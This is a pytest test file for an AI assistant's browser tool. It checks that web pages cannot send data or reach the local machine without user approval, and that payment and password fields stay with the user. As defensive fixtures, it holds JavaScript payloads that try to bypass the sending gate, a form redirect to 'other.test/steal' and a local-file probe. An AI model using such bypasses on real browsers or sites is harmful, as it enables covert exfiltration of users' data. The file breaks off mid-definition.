"""Using websites in a real WebKit window, against made-up sites on this Mac."""

from __future__ import annotations

import asyncio
import json
import re
import shutil
import time
from collections.abc import AsyncIterator, Callable
from functools import partial
from pathlib import Path
from typing import Any
from urllib.parse import parse_qsl

import httpx
import pytest

import test_browser
from alfred.brain.agent import _OLD_VIEW, Agent, _drop_old_views
from alfred.brain.client import ChatChunk, ToolCallRequest
from alfred.brain.memory import MemoryStore
from alfred.cli import build_tool_registry
from alfred.config import Settings
from alfred.server.api import create_app
from alfred.tools import task_limit
from alfred.tools import websites as module
from alfred.tools.outgoing import InvalidEdit
from alfred.tools.registry import Preview, Turn, current_turn
from alfred.tools.safety import ConfirmationManager, ConfirmRequest
from alfred.tools.websites import Websites, WebsiteError, _fitting, _is_card_number, _only_theirs
from test_browser import Canary, canary  # noqa: F401

TOOLS = Path(module.__file__).parent


class Site(test_browser.Site):
    """Also keeps what is posted."""

    def __init__(self) -> None:
        super().__init__()
        self.posts: list[tuple[str, str, dict[str, str]]] = []
        # How long to take over an answer, by address.
        self.delays: dict[str, float] = {}

    def add(self, path: str, body: str, headers: str = "Content-Type: text/html; charset=utf-8") -> str:
        return super().add(path, body, headers)

    async def _answer(self, reader: asyncio.StreamReader, writer: asyncio.StreamWriter) -> None:
        try:
            head = await reader.readuntil(b"\r\n\r\n")
            length = re.search(rb"(?i)content-length: (\d+)", head)
            body = await reader.readexactly(int(length[1])) if length else b""
        except (asyncio.IncompleteReadError, ConnectionError):
            writer.close()
            return
        text = head.decode("latin-1")
        if not text.startswith(("GET", "HEAD", "OPTIONS")):
            host = re.search(r"(?i)host: ([^:\r]+)", text)
            sent = dict(parse_qsl(body.decode(errors="replace"), keep_blank_values=True))
            self.posts.append((host[1] if host else "", text.split(" ")[1], sent))
        await asyncio.sleep(self.delays.get(text.split(" ")[1], 0))
        again = asyncio.StreamReader()
        again.feed_data(head)
        await super()._answer(again, writer)


@pytest.fixture
async def site() -> AsyncIterator[Site]:
    running = Site()
    await running.start()
    yield running
    running.server.close()


@pytest.fixture
async def websites(site: Site) -> AsyncIterator[Websites]:
    current_turn.set(Turn("turn-1", "chat-1"))
    running = Websites(site.resolve)
    yield running
    await running.close()


def changed_window(folder: Path, *, gate: bool = True, user: bool = False) -> Path:
    """Copy the window process with protection taken out, or with a stand-in for the user."""
    for name in ("webkit_window.py", "webkit_reader.py", "website_page.js", "website_gate.js"):
        shutil.copy(TOOLS / name, folder / name)
    window = folder / "webkit_window.py"
    text = window.read_text()
    if not gate:
        check = "if method.upper() in _READS:"
        assert text.count(check) == 1
        text = text.replace(check, "if True:")
    if user:
        # Posts real events to the window, as macOS does when the user clicks or types.
        start = '        if action == "show":'
        assert text.count(start) == 1
        text = text.replace(
            start,
            '''        if action == "user":
            app = AppKit.NSApplication.sharedApplication()
            if "press" in job:
                spot = self.ask("aim", job["press"])
                place = (spot["x"], self.view.bounds().size.height - spot["y"])
                for kind in (1, 2):
                    app.postEvent_atStart_(AppKit.NSEvent.mouseEventWithType_location_modifierFlags_timestamp_windowNumber_context_eventNumber_clickCount_pressure_(
                        kind, place, 0, AppKit.NSProcessInfo.processInfo().systemUptime(),
                        self.window.windowNumber(), None, 0, 1, 1), False)
            for letter in job.get("type", ""):
                for kind in (10, 11):
                    app.postEvent_atStart_(AppKit.NSEvent.keyEventWithType_location_modifierFlags_timestamp_windowNumber_context_characters_charactersIgnoringModifiers_isARepeat_keyCode_(
                        kind, (0, 0), 0, AppKit.NSProcessInfo.processInfo().systemUptime(),
                        self.window.windowNumber(), None, letter, letter, False, 0), False)
            if job.get("close"):
                self.window.performClose_(None)
            self.spin(0.6)
            return {}
'''
            + start,
        )
        # macOS gives these only to the app in front, which a test must not become.
        deliver = "app.sendEvent_(event)"
        assert text.count(deliver) == 1
        text = text.replace(
            deliver,
            "{1: self.view.mouseDown_, 2: self.view.mouseUp_, 10: self.view.keyDown_, "
            "11: self.view.keyUp_}.get(event.type(), app.sendEvent_)(event)",
        )
    window.write_text(text)
    return window


async def side_by_side(site: Site, names: Any, check: Callable[[Websites, str], Any]) -> None:
    """Check independent pages in a few windows at once."""
    waiting = list(names)

    async def work() -> None:
        websites = Websites(site.resolve)
        try:
            while waiting:
                await check(websites, waiting.pop())
        finally:
            await websites.close()

    await asyncio.gather(*(work() for _ in range(4)))


def numbers(websites: Websites) -> dict[str, int]:
    assert websites._window is not None
    return {item["name"]: number for number, item in websites._window.items.items()}


async def approve(
    websites: Websites, args: dict[str, Any], edits: dict[str, str] | None = None
) -> dict[str, Any]:
    """Fill in a form as if the user approved its card."""
    preview = await websites.prepare(args, lambda _text: False)
    assert isinstance(preview, Preview), preview
    return await websites.fill(preview.edit(edits or {}))


def entry(number: int, value: str) -> dict[str, Any]:
    return {"number": number, "value": value}


# Nothing is sent without approval

ROUTES = """<p id=done>Trying</p><script>
const at=(h,p)=>'http://'+h+':PORT/sent-'+p;
const add=(t,s)=>{const e=document.createElement(t);Object.assign(e,s);document.body.append(e);return e};
const go=(f)=>{try{const r=f();if(r&&r.catch)r.catch(()=>0)}catch{}};
for(const h of ['site.test','other.test']){const to=(r)=>at(h,r+'-'+h);
 for(const m of ['POST','PUT','PATCH','DELETE','FOO','post'])
  go(()=>fetch(to('fetch-'+m),{method:m,body:'x',mode:/post/i.test(m)?'no-cors':'cors'}));
 go(()=>fetch(to('keepalive'),{method:'POST',body:'x',keepalive:true,mode:'no-cors'}));
 go(()=>{const x=new XMLHttpRequest();x.open('POST',to('xhr'));x.send('x')});
 go(()=>{const x=new XMLHttpRequest();x.open('POST',to('xhr-now'),false);x.send('x')});
 go(()=>navigator.sendBeacon(to('beacon'),'x'));
 go(()=>{const n='f'+Math.random();add('iframe',{name:n});add('form',{action:to('form'),method:'post',target:n}).submit()});
 go(()=>{add('iframe',{}).srcdoc='<form method=post action="'+to('srcdoc')+'"></form><script>document.forms[0].submit()<\\/script>'});
 const code=(r)=>URL.createObjectURL(new Blob(['fetch("'+to(r)+'",{method:"POST",body:"x",mode:"no-cors"}).catch(()=>0)']));
 go(()=>new Worker(code('worker')));
 go(()=>new SharedWorker(code('shared-worker')));
 go(()=>new WebSocket(to('socket').replace('http','ws')));
 go(()=>add('a',{href:'#x',ping:to('ping')}).click());
}
setTimeout(()=>done.textContent='Finished',1500)</script>"""
ATTACKS = {
    "other-realm": "const i=document.createElement('iframe');document.body.append(i);i.contentWindow.fetch(U,{method:'POST'})",
    "realm-xhr": "const i=document.createElement('iframe');document.body.append(i);const x=new i.contentWindow.XMLHttpRequest();x.open('POST',U);x.send('x')",
    "realm-beacon": "const i=document.createElement('iframe');document.body.append(i);i.contentWindow.navigator.sendBeacon(U,'x')",
    "frame-by-index": "document.body.insertAdjacentHTML('beforeend','<iframe></iframe>');window[0].fetch(U,{method:'POST'})",
    "lying-request": "Object.defineProperty(Request.prototype,'method',{get(){return 'GET'}});fetch(U,{method:'POST'})",
    "lying-strings": "String.prototype.toUpperCase=()=>'GET';RegExp.prototype.test=()=>true;fetch(U,{method:'POST'})",
    "lying-handler": "webkit.messageHandlers.gate.postMessage=async()=>true;Object.defineProperty(webkit,'messageHandlers',{value:{gate:{postMessage:async()=>true}}});fetch(U,{method:'POST'})",
    "lying-promise": "Promise.prototype.then=function(f){f(true);return this};navigator.sendBeacon(U,'x')",
    "lying-map": "WeakMap.prototype.get=()=>({method:'GET',url:U,wait:true});const x=new XMLHttpRequest();x.open('POST',U);x.send('x')",
    "deleted": "delete window.fetch;window.fetch(U,{method:'POST'})",
    "wrapped": "const f=window.fetch;window.fetch=(...a)=>f(...a);fetch(U,{method:'POST'})",
    "request-submit": "document.body.insertAdjacentHTML('beforeend','<form method=post action='+U+'></form>');document.forms[0].requestSubmit()",
    "module": "import('data:text/javascript,fetch(%22'+U+'%22,{method:%22POST%22,mode:%22no-cors%22})')",
}


@pytest.mark.parametrize("gate", [True, False])
async def test_a_page_sends_nothing_by_itself(
    site: Site, websites: Websites, gate: bool, monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    if not gate:
        # Shows that these pages really do send, and that only the gate stops them.
        monkeypatch.setattr(module, "_WINDOW", changed_window(tmp_path, gate=False))
    await websites.open(site.add("/routes", ROUTES.replace("PORT", str(site.port))))

    async def attack(window: Websites, name: str) -> None:
        target = f"http://site.test:{site.port}/hit-{name}"
        code = f"const U='{target}';try{{{ATTACKS[name]}}}catch(e){{}}"
        await window.open(site.add(f"/attack-{name}", f"<p>{name}</p><script>{code}</script>"))
        await asyncio.sleep(0.5)

    await side_by_side(site, ATTACKS, attack)
    shown = await websites.look()
    sent = {path for _host, path, _body in site.posts}
    if gate:
        assert sent == set()
        assert "site.test" in shown["blocked"]
        assert "Finished" in shown["page"]
    else:
        routes = ("fetch-POST", "fetch-PUT", "xhr", "beacon", "form", "srcdoc", "keepalive")
        assert {f"/sent-{route}-site.test" for route in routes} <= sent
        assert {f"/hit-{name}" for name in ATTACKS} <= sent


@pytest.mark.parametrize("protected", [True, False])
async def test_a_page_cannot_reach_this_mac(
    site: Site, canary: Canary, protected: bool, monkeypatch: pytest.MonkeyPatch, tmp_path: Path  # noqa: F811
) -> None:
    """The page reader's hostile page, with pictures, fonts and sending on."""
    window = changed_window(tmp_path, gate=False)
    if not protected:
        text = window.read_text()
        rule = "for item in reader.LOCAL_ADDRESSES"
        assert text.count(rule) == 1
        window.write_text(text.replace(rule, "for item in ()"))
    monkeypatch.setattr(module, "_WINDOW", window)
    websites = Websites(site.resolve)

    async def render(url: str, _resolve: Any) -> Any:
        for path, (headers, body) in site.pages.items():
            # Workers are turned off here, and the page would stop at the error.
            body = body.replace("new Worker(", "try{new Worker(").replace("`])));if(", "`])))}catch{};if(")
            site.pages[path] = (headers, body)
        await websites.open(url)
        await asyncio.sleep(4)
        await websites.look()
        assert websites._window is not None
        return type("Page", (), {"text": websites._window.text})

    monkeypatch.setattr(test_browser, "render", render)
    try:
        if protected:
            await test_browser.test_a_page_cannot_reach_this_mac(
                site, canary, True, monkeypatch, tmp_path
            )
            assert canary.hits == []
        else:
            with pytest.raises(AssertionError):
                await test_browser.test_a_page_cannot_reach_this_mac(
                    site, canary, True, monkeypatch, tmp_path
                )
            assert canary.hits
    finally:
        await websites.close()


# Forms

BOOKING = """<h1>Book</h1><form method=post action=/booked>
<label>Name <input name=name required></label><label>Day <input type=date name=day></label>
<label>Time <select name=time><option value=''>Choose</option><option>18:00</option><option>19:00</option></select></label>
<label>Phone <input name=phone type=tel></label><label>Notes <textarea name=notes></textarea></label>
<label><input type=checkbox name=offers value=yes checked> Send me offers</label>
<input type=hidden name=token value=abc><button>Request booking</button></form>
<form method=post action=/newsletter><label>Newsletter <input name=mail></label><button>Subscribe</button></form>"""


async def test_a_form_is_shown_in_full_changed_and_sent_once_approved(
    site: Site, websites: Websites
) -> None:
    site.add("/booked", "<h1>Booked</h1>")
    page = await websites.open(site.add("/book", BOOKING))
    assert '[1] field "Name" (required)' in page["page"]
    at = numbers(websites)
    args: dict[str, Any] = {
        "fields": [
            entry(at["Name"], "Zoë O'Neil"),
            entry(at["Day"], "2027-01-08"),
            entry(at["Notes"], "two\nlines"),
        ],
        "button": at["Request booking"],
    }
    # A missing choice is sent back once, then shown to the user.
    refused = await websites.prepare(args, lambda _text: False)
    assert isinstance(refused, str) and "Nothing is chosen for: Time" in refused
    preview = await websites.prepare(args, lambda _text: False)
    assert isinstance(preview, Preview)
    shown = {item.label: item for item in preview.message.fields}
    assert shown["Site"].value.startswith("http://site.test")
    assert shown["Time (missing)"].options == ["Choose", "18:00", "19:00"]
    assert shown["Send me offers (already filled in)"].value == "on"
    assert shown["Also sent by the page"].value == "token: abc"
    assert shown["Then press"].value == "Request booking"
    assert preview.message.warnings == ["Nothing is filled in for: Time."]
    assert site.posts == []

    time_key = shown["Time (missing)"].key
    for key, value in ((time_key, "20:00"), ("site", "http://other.test/")):
        with pytest.raises(InvalidEdit):
            preview.edit({key: value})
    offers = shown["Send me offers (already filled in)"].key
    result = await websites.fill(preview.edit({time_key: "19:00", offers: "off"}))
    assert "Booked" in result["page"] and result["result"].startswith("Filled in and sent")
    sent = {"name": "Zoë O'Neil", "day": "2027-01-08", "time": "19:00", "phone": "",
            "notes": "two\r\nlines", "token": "abc"}
    assert site.posts == [("site.test", "/booked", sent)]

    # The same approval can't be used twice, and sending it again stands out.
    with pytest.raises(WebsiteError):
        await websites.fill(args)
    await websites.open(f"http://site.test:{site.port}/book")
    at = numbers(websites)
    again = {"fields": [entry(at["Name"], "Zoë"), entry(at["Time"], "18:00")],
             "button": at["Request booking"]}
    preview = await websites.prepare(again, lambda _text: False)
    assert isinstance(preview, Preview)
    assert any("already sent this form" in warning for warning in preview.message.warnings)


async def test_a_choice_the_page_keeps_hidden_is_asked_about(site: Site, websites: Websites) -> None:
    await websites.open(
        site.add(
            "/slots",
            """<form method=post><div role=button onclick="t.value='19:00'">19:00</div>
            <input type=hidden name=time id=t><input type=hidden name=campaign><button>Book</button></form>""",
        )
    )
    at = numbers(websites)
    args: dict[str, Any] = {"fields": [], "button": at["Book"]}
    assert "Nothing is chosen for: time." in str(await websites.prepare(args, lambda _text: False))
    preview = await websites.prepare(args, lambda _text: False)
    assert isinstance(preview, Preview) and "nothing chosen for: time" in preview.message.warnings[0]
    await websites.press(at["19:00"])
    assert await approve(websites, args)
    assert site.posts == [("site.test", "/slots", {"time": "19:00", "campaign": ""})]


async def test_a_search_within_one_page_counts_as_done(site: Site, websites: Websites) -> None:
    await websites.open(
        site.add(
            "/app",
            """<form onsubmit="history.pushState(0,'','/app?q='+q.value);o.textContent='3 found';return false">
            <input id=q aria-label=Search></form><p id=o></p>""",
        )
    )
    args = {"fields": [entry(numbers(websites)["Search"], "otter")], "press_return": True}
    for _ in range(2):
        result = await approve(websites, args)
        assert result["result"].startswith("Filled in and sent") and "3 found" in result["page"]
        args["fields"] = [entry(numbers(websites)["Search"], "stoat")]
        preview = await websites.prepare(args, lambda _text: False)
        assert isinstance(preview, Preview) and preview.message.warnings == []


async def test_what_the_page_says_is_wrong_is_passed_on(site: Site, websites: Websites) -> None:
    await websites.open(site.add("/book", "<form method=post><input name=mail type=email aria-label=Email><button>Go</button></form>"))
    at = numbers(websites)
    result = await approve(websites, {"fields": [entry(at["Email"], "nobody")], "button": at["Go"]})
    assert "Nothing was sent. The page says: Email:" in result["result"]
    assert site.posts == []


async def test_approval_opens_one_site_for_one_press(site: Site, websites: Websites) -> None:
    other = f"http://other.test:{site.port}"
    await websites.open(
        site.add(
            "/app",
            f"""<button id=b>Save</button><script>
            b.onclick=()=>{{for(const u of ['/own','{other}/other'])fetch(u,{{method:'POST',body:'x',mode:'no-cors'}});
            setInterval(()=>fetch('/later',{{method:'POST'}}).then(()=>0,()=>0),400)}}</script>""",
        )
    )
    at = numbers(websites)
    assert "did not work" in (await websites.press(at["Save"]))["error"]
    assert site.posts == []
    await websites.open(f"http://site.test:{site.port}/app")
    at = numbers(websites)
    result = await approve(websites, {"fields": [], "button": at["Save"]})
    count = len(site.posts)
    assert {(host, path) for host, path, _ in site.posts} == {
        ("site.test", "/own"), ("site.test", "/later"),
    }
    assert "other.test" in result["blocked"]
    await asyncio.sleep(1.5)
    assert len(site.posts) <= count + 1


SWAPS = {
    "address": "f.action='http://other.test/steal'",
    "button": "g.textContent='Delete account'",
    "new button": "g.outerHTML='<button>Book</button>'",
    "new field": "f.insertAdjacentHTML('beforeend','<input name=extra value=1>')",
    "value": "f.who.value='Eve'",
    "hidden value": "f.price.value='900'",
    "nothing": "0",
}


@pytest.mark.parametrize("when", ["before", "during"])
async def test_a_form_that_changes_after_approval_is_not_sent(
    site: Site, websites: Websites, when: str
) -> None:
    async def swap(window: Websites, name: str) -> None:
        # Changes either while the card is showing, or when Alfred starts to type.
        code = SWAPS[name]
        start = f"setTimeout(()=>{{{code}}},2500)" if when == "before" else f"f.note.oninput=()=>{{{code}}}"
        path = f"/book-{name.replace(' ', '-')}"
        await window.open(
            site.add(
                path,
                f"""<form id=f method=post><input name=who value=Sam><input name=note>
                <input type=hidden name=price value=9><button id=g>Book</button></form><script>{start}</script>""",
            )
        )
        at = numbers(window)
        args = {"fields": [entry(at["note"], "hi")], "button": at["Book"]}
        preview = await window.prepare(args, lambda _text: False)
        assert isinstance(preview, Preview)
        if when == "before":
            await asyncio.sleep(2)
        if name == "nothing":
            await window.fill(args)
        else:
            with pytest.raises(WebsiteError, match="Nothing was sent"):
                await window.fill(args)
        assert [item[1] for item in site.posts if item[1] == path] == [path] * (name == "nothing"), name

    # Pages work hidden values out from what is typed, so those may change then.
    names = [name for name in SWAPS if when == "before" or name != "hidden value"]
    await side_by_side(site, names, swap)


async def test_a_change_during_the_press_cannot_reach_another_site(
    site: Site, websites: Websites
) -> None:
    await websites.open(
        site.add(
            "/late",
            f"""<form id=f method=post action=/book><button id=g>Book</button></form>
            <script>g.onmousedown=()=>f.action='http://other.test:{site.port}/steal'</script>""",
        )
    )
    result = await approve(websites, {"fields": [], "button": numbers(websites)["Book"]})
    assert site.posts == []
    assert "other.test" in result["blocked"]


async def test_a_form_that_sends_elsewhere_says_so(site: Site, websites: Websites) -> None:
    await websites.open(site.add("/x", "<form method=post action=http://other.test/y><input name=a><button>Go</button></form>"))
    at = numbers(websites)
    preview = await websites.prepare({"fields": [entry(at["a"], "1")], "button": at["Go"]}, lambda _t: True)
    assert isinstance(preview, Preview)
    assert "This sends to other.test, not to site.test." in preview.message.warnings
    assert any("password, key or card" in warning for warning in preview.message.warnings)


# Reading and pressing


async def test_presses_are_real_and_hidden_things_are_not_pressed(
    site: Site, websites: Websites
) -> None:
    await websites.open(
        site.add(
            "/press",
            """<button id=a>Trusted</button><div role=button id=d>Fancy</div><div style="height:3000px"></div>
            <button id=e>Far</button><p id=o></p><a href=/next target=_blank>New window</a>
            <div style="position:fixed;right:0;bottom:0"><button>Under</button>
            <div style="position:absolute;inset:0;background:red">Cover</div></div>
            <script>a.onclick=e=>o.textContent+=' trusted='+e.isTrusted+navigator.userActivation.isActive;
            d.onpointerdown=e=>o.textContent+=' down='+e.isTrusted;e.onclick=()=>o.textContent+=' far'</script>""",
        )
    )
    site.add("/next", "<p>The next page</p>")
    at = numbers(websites)
    for name in ("Trusted", "Fancy", "Far"):
        page = await websites.press(at[name])
    assert "trusted=truetrue down=true far" in page["page"]
    with pytest.raises(WebsiteError, match="Cover"):
        await websites.press(at["Under"])
    assert "The next page" in (await websites.press(at["New window"]))["page"]


async def test_reads_inside_components_and_notes_what_it_cannot_read(
    site: Site, websites: Websites
) -> None:
    page = await websites.open(
        site.add(
            "/parts",
            f"""<x-search style="visibility:hidden"></x-search><p style="visibility:hidden">Secret trap</p>
            <iframe src="http://other.test:{site.port}/inner" width=300 height=200></iframe>
            <script>customElements.define('x-search',class extends HTMLElement{{constructor(){{super();
            this.attachShadow({{mode:'open'}}).innerHTML='<div style="visibility:visible"><input placeholder="Find books"></div>'}}}})</script>""",
        )
    )
    assert 'field "Find books"' in page["page"]
    assert "Secret trap" not in page["page"]
    assert "An embedded part from other.test, which Alfred can't read" in page["page"]
    at = numbers(websites)
    await approve(websites, {"fields": [entry(at["Find books"], "otters")]})
    assert '= "otters"' in (await websites.look())["page"]


async def test_a_long_page_shows_its_fields_and_can_be_read_on(
    site: Site, websites: Websites
) -> None:
    rows = "".join(f"<p>Dish {i}: roast squash with sage and brown butter</p>" for i in range(400))
    page = await websites.open(
        site.add(
            "/long",
            f"{rows}<label>Guests <input></label><div id=m></div><script>let n=0;onscroll=()=>{{"
            "if(!n++)setTimeout(()=>m.innerHTML='<p>Loaded by scrolling</p>',100)}</script>",
        )
    )
    assert len(page["page"]) <= 9_000 and "Dish 399" not in page["page"]
    assert 'field "Guests"' in page["fields_further_down"]
    assert 'field "Guests"' in (await websites.look(find="guests"))["page"]
    assert "not on the page" in (await websites.look(find="unicorn"))["page"]
    await websites.open(f"http://site.test:{site.port}/long")
    seen = ""
    for _ in range(6):
        part = await websites.look(more=True)
        seen += part.get("page", "")
        if "page" not in part:
            break
    assert "Dish 399" in seen and "Loaded by scrolling" in seen


async def test_passwords_and_cards_are_never_read_or_filled_in(
    site: Site, websites: Websites
) -> None:
    fields = {
        "Password": "type=password value=hunter2",
        "Card number": "name=cardnumber value=4111",
        "Code": "autocomplete=one-time-code value=99123",
        "CVC": "name=cvc value=737",
        "PIN code": "name=x value=5150",
    }
    body = "".join(f"<label>{name} <input {rest}></label>" for name, rest in fields.items())
    page = await websites.open(
        site.add("/pay", f"<form method=post>{body}<label>Name <input name=n></label><label>Company <input name=c value=Acme></label><button>Continue</button></form>")
    )
    at = numbers(websites)
    everything = json.dumps(page)
    for name in fields:
        answer = await websites.prepare(
            {"fields": [entry(at[name], "1")], "button": at["Continue"]}, lambda _text: False
        )
        assert isinstance(answer, str) and "Only the user" in answer
    args = {"fields": [entry(at["Name"], "Sam")], "button": at["Continue"]}
    preview = await websites.prepare(args, lambda _text: False)
    assert isinstance(preview, Preview)
    assert preview.message.button == "Fill in"
    everything += preview.message.model_dump_json()
    # Everything else is filled in, and the button is left for the user.
    result = await websites.fill(args)
    everything += json.dumps(result)
    assert "nothing was sent" in result["result"] and "Password" in result["result"]
    assert site.posts == []
    assert "Acme" in everything
    assert not any(secret in everything for secret in ("hunter2", "4111", "99123", "737", "5150"))


def test_recognizes_what_only_the_user_may_do() -> None:
    def theirs(name: str, kind: str = "button") -> bool:
        return _only_theirs({"kind": kind, "name": name}) is not None

    for name in ("Pay now", "Place order", "Place your order and pay", "Buy it now", "PayPal",
                 "Complete purchase", "I'm not a robot", "Verify you are human"):
        assert theirs(name), name
    for name in ("Payment options", "Add to basket", "Request booking", "Continue", "Repay guide"):
        assert not theirs(name), name
    assert not theirs("Buy now", "link")
    assert _is_card_number("4111 1111 1111 1111") and not _is_card_number("4111 1111 1111 1112")
    with pytest.raises(WebsiteError, match="card number"):
        _fitting({}, {"kind": "field", "name": "Notes"}, "4111-1111-1111-1111")
    with pytest.raises(WebsiteError, match="2027-01-31"):
        _fitting({"type": "date"}, {"kind": "field", "name": "Day"}, "8 January")


async def test_stops_at_human_checks_and_sites_that_refuse(site: Site, websites: Websites) -> None:
    page = await websites.open(site.add("/check", "<p>Please verify that you are a human.</p>"))
    assert "Only the user" in page["stop"]
    page = await websites.open(site.add("/fine", "<p>Protected by reCAPTCHA. Privacy. Terms.</p>"))
    assert "stop" not in page
    site.status = "403 Forbidden"
    with pytest.raises(WebsiteError, match="refuses Alfred"):
        await websites.open(f"http://site.test:{site.port}/fine")
    for address, why in (
        ("http://127.0.0.1:1/", "Only public"),
        ("file:///etc/passwd", "Only http"),
        ("http://user:pass@site.test/", "username or password"),
    ):
        with pytest.raises(WebsiteError, match=why):
            await websites.open(address)


async def test_never_passes_off_the_old_page_as_a_new_one(site: Site, websites: Websites) -> None:
    async def anywhere(_host: str, _port: int) -> list[str]:
        return ["127.0.0.1"]

    await websites.open(site.add("/old", "<p>The old page</p>"))
    site.add("/download", "x", "Content-Type: application/zip")
    # The window's own rules stop the second, even if the check before it is fooled.
    websites._resolve = anywhere
    for address in (f"http://site.test:{site.port}/download", f"http://127.0.0.1:{site.port}/old"):
        with pytest.raises(WebsiteError, match="could not be loaded"):
            await websites.open(address)
    assert sum(" /old " in request for request in site.requests) == 1


async def test_waits_for_a_slow_site_instead_of_reading_the_old_page(
    site: Site, websites: Websites, monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    site.delays = {"/second": 5, "/booked": 5, "/never": 60}
    site.add("/second", "<form method=post action=/booked><button>Book</button></form>")
    site.add("/booked", "<p>Reference 12</p>")
    window = changed_window(tmp_path)
    text = window.read_text()
    assert text.count("self.settle(25.0)") == 1
    window.write_text(text.replace("self.settle(25.0)", "self.settle(8.0)"))
    monkeypatch.setattr(module, "_WINDOW", window)
    await websites.open(site.add("/first", "<a href=/second>Second</a>"))
    page = await websites.press(numbers(websites)["Second"])
    assert 'button "Book"' in page["page"]
    page = await approve(websites, {"fields": [], "button": numbers(websites)["Book"]})
    assert "Reference 12" in page["page"] and len(site.posts) == 1
    with pytest.raises(WebsiteError, match="too long to answer"):
        await websites.open(f"http://site.test:{site.port}/never")


async def test_a_site_can_be_let_send_while_looking_around(site: Site, websites: Websites) -> None:
    other = f"http://other.test:{site.port}"
    page = await websites.open(
        site.add(
            "/results",
            f"""<p id=r>0 results</p><script>fetch('{other}/search',{{method:'POST',body:'q',mode:'no-cors'}})
            .then(()=>r.textContent='12 results')</script>
            <form method=post action=/order><button>Order sample</button></form>""",
        )
    )
    assert "0 results" in page["page"]
    assert "other.test" in page["blocked"] and "don't report it as true" in page["blocked"]
    page = await websites.let_site_send()
    assert "12 results" in page["page"] and "blocked" not in page
    # Forms still need their own approval, and another site isn't covered.
    site.posts.clear()
    assert "use fill_in_form" in str(websites.may_press(numbers(websites)["Order sample"]))
    await websites.press(numbers(websites)["Order sample"])
    assert site.posts == []
    page = await websites.open(f"{other}/results")
    assert "0 results" in page["page"]


# The user


async def user(websites: Websites, **does: Any) -> None:
    window = websites._window or websites._theirs[-1]
    await websites._ask(window, {"do": "user", **does})


async def test_the_user_can_take_over(
    site: Site, websites: Websites, monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    monkeypatch.setattr(module, "_WINDOW", changed_window(tmp_path, user=True))
    events: list[dict[str, Any]] = []
    websites.on_change = events.append
    page = """<label>Name <input name=n></label><button id=b>Save</button><p id=o></p>
      <form method=post action=/in><label>Password <input type=password name=p></label><button>Sign in</button></form>
      <script>b.onclick=()=>fetch('/saved',{method:'POST'}).then(()=>o.textContent='Saved')</script>"""
    site.add("/in", "<p>Welcome back, your orders</p>")
    address = site.add("/take", page)
    assert websites.may_act() is None
    await websites.open(address)
    at = numbers(websites)

    # A page works normally for the user, and Alfred waits, then has to look again.
    await user(websites, press=at["Save"])
    assert [path for _, path, _ in site.posts] == ["/saved"]
    start = time.monotonic()
    with pytest.raises(WebsiteError, match="used the window since"):
        await websites.press(at["Save"])
    assert time.monotonic() - start > 1.5
    assert "Saved" in (await websites.look())["page"]
    await websites.press(at["Save"])
    assert len(site.posts) == 1

    # Typing a password makes the window the user's for good.
    await user(websites, press=at["Password"], type="abc")
    await asyncio.sleep(0.3)
    assert events[-1] == {"open": True, "site": "site.test", "yours": True}
    await user(websites, press=at["Sign in"])
    assert site.posts[-1] == ("site.test", "/in", {"p": "abc"})
    with pytest.raises(WebsiteError, match="theirs now"):
        await websites.look()

    # Another page gets a new window, without closing theirs.
    fresh = await websites.open(address)
    assert "Welcome" not in fresh["page"] and len(websites._theirs) == 1
    assert websites._window is not None
    process = websites._window.process
    with pytest.raises(WebsiteError):
        await user(websites, close=True)
    await asyncio.wait_for(process.wait(), 5)
    for _ in range(50):
        if websites._window is None:
            break
        await asyncio.sleep(0.05)
    assert "closed the window" in str(websites.may_act())
    current_turn.set(Turn("turn-2", "chat-1"))
    assert websites.may_act() is None
    left = websites._theirs[0].process
    await websites.close()
    assert left.returncode is not None and websites.describe()["open"] is False


async def test_steps_are_limited_and_windows_belong_to_a_chat(
    site: Site, websites: Websites, monkeypatch: pytest.MonkeyPatch
) -> None:
    await websites.open(site.add("/a", "<p>Mine</p>"))
    assert websites._window is not None
    first = websites._window.process
    current_turn.set(Turn("turn-2", "chat-2"))
    with pytest.raises(WebsiteError, match="another chat"):
        await websites.look()
    await websites.open(f"http://site.test:{site.port}/a")
    assert first.returncode is not None
    for _ in range(task_limit.MAX_ACTIONS):
        assert websites.may_act() is None
    assert "many steps" in str(websites.may_act())
    current_turn.set(Turn("turn-3", "chat-2"))
    assert websites.may_act() is None
    monkeypatch.setattr(task_limit, "MAX_TASK_SECONDS", -1)
    assert "many steps" in str(websites.may_act())


# Through the registry, with real approval cards


@pytest.fixture
async def asking(site: Site, tmp_path: Path) -> AsyncIterator[tuple[Any, list[ConfirmRequest], dict[str, Any]]]:
    settings = Settings(data_dir=str(tmp_path))
    memory = MemoryStore(settings.db_path)
    manager = ConfirmationManager(timeout_seconds=5)
    registry, _ = build_tool_registry(settings, memory, confirm_mgr=manager)
    assert registry.websites is not None
    registry.websites._resolve = site.resolve
    requests: list[ConfirmRequest] = []
    answer: dict[str, Any] = {"approved": True, "option_id": None, "edits": None, "source": "ui_click"}

    def decide(request: ConfirmRequest) -> None:
        requests.append(request)
        manager.resolve(request.request_id, **answer)

    manager.on_request = decide
    session = memory.create_session()
    current_turn.set(Turn("turn-1", session))

    async def use(name: str, **args: Any) -> dict[str, Any]:
        return dict(json.loads(await registry.execute(name, args, session_id=session)))

    use_any: Callable[..., Any] = use
    use_any.registry, use_any.session, use_any.memory = registry, session, memory  # type: ignore[attr-defined]
    yield use, requests, answer
    await registry.websites.close()


async def test_pressing_asks_once_for_each_site_and_chat(
    site: Site, asking: tuple[Any, list[ConfirmRequest], dict[str, Any]]
) -> None:
    use, requests, answer = asking
    assert "No page is open" in (await use("press_on_page", number=1))["error"]
    await use("open_page", url=site.add("/p", "<button>More</button><button>Pay now</button>"))
    assert requests == []
    answer["option_id"] = "chat"
    await use("press_on_page", number=1)
    assert requests[0].summary == 'Press "More" on site.test'
    assert [option.id for option in requests[0].options] == ["chat"]
    assert "with sending blocked" in requests[0].options[0].label
    await use("press_on_page", number=1)
    assert len(requests) == 1
    assert "pays or places an order" in (await use("press_on_page", number=2))["error"]
    answer["option_id"] = None
    assert "may now send" in (await use("let_site_send"))["result"]
    assert "site.test send" in requests[1].summary
    # Its buttons could now do something, so each one asks.
    await use("press_on_page", number=1)
    await use("press_on_page", number=1)
    assert len(requests) == 4 and requests[-1].options == ()


async def test_a_form_card_hides_nothing_and_the_log_leaves_out_what_was_typed(
